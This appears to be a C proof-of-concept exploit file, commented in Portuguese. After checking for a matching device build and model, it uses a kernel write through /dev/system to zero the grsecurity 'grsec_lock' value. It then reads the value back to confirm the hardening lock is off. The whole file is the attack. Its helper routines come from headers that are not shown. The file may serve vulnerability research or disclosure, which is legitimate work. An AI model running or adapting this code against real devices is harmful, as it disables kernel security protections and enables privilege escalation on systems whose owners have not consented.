/* zero_grsec.c - zera grsec_lock via /dev/system.
 * Gate por build/kernel/modelo; confere ioctl + readback. */
#include <stdio.h>
#include "aoc_poc.h"
#include "aoc_target.h"

int main(void) {
    aoc_target_t t;
    char why[256];
    if (!aoc_detect_target(&t, why, sizeof(why))) {
        fprintf(stderr, "TARGET FAIL: %s\n", why);
        return 2;
    }
    printf("TARGET ok id=%s build=%s model=%s/%s\n", t.id, t.build, t.model_number, t.model_name);
    int fd = aoc_open_system();
    if (fd < 0) { perror("open /dev/system"); return 1; }
    uint32_t zero = 0;
    int rc = aoc_kwrite(fd, t.grsec_lock, &zero, sizeof(zero));
    printf("zero grsec_lock rc=%d errno=%d\n", rc, errno);
    if (rc == 0) {
        uint32_t chk = ~0U;
        int rrc = aoc_kread(fd, t.grsec_lock, &chk, sizeof(chk));
        if (rrc != 0 || chk != 0) {
            printf("verify grsec_lock rc=%d errno=%d val=%u\n", rrc, errno, chk);
            rc = -1;
        } else {
            printf("verify grsec_lock ok (0)\n");
        }
    }
    close(fd);
    return rc ? 1 : 0;
}
